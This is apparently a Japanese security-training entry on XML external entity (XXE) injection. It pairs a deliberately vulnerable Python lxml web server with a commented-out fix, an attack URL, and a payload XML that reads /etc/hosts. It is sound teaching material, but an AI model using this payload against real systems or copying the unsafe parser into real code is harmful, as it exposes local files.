## XXE-04

単純なXXE

## 脆弱なソースコード (python lxml)

```
# pip install lxml
from lxml.etree import XMLParser, parse
from http.server import SimpleHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs, urlparse

class RequestHandler(SimpleHTTPRequestHandler, object):
    def do_GET(self):
        try:
            parsed_path = urlparse(self.path)
            query=parse_qs(parsed_path.query)
            xml_parser = XMLParser()
            parsed_xml = parse(query['url'][0], xml_parser)
            root_node  = parsed_xml.getroot()
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            for child in root_node.iter():
                self.wfile.write((child.tag +':'+ child.text+'\n').encode('utf-8'))
        except OSError:
            self.send_error(404, "No file")
            self.end_headers()
        except :
            self.send_error(400, "NG!")
            self.end_headers()

server = HTTPServer(('', 9999), RequestHandler)
server.serve_forever()

# 攻撃されないようにするには
#xml_parser = XMLParser(resolve_entities=False, no_network=True)

```

## 攻撃方法

`http://localhost:9999/?url=http://192.168.5.33/hack/test.xml`


### XMLファイルの中身
```
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/hosts" >]>
<root>
<user>
<id>1</id>
<name>&xxe;</name>
</user>
</root>

```


## 参考

https://rules.sonarsource.com/python/RSPEC-2755
https://github.com/MisakiKata/python_code_audit/blob/master/XXE.md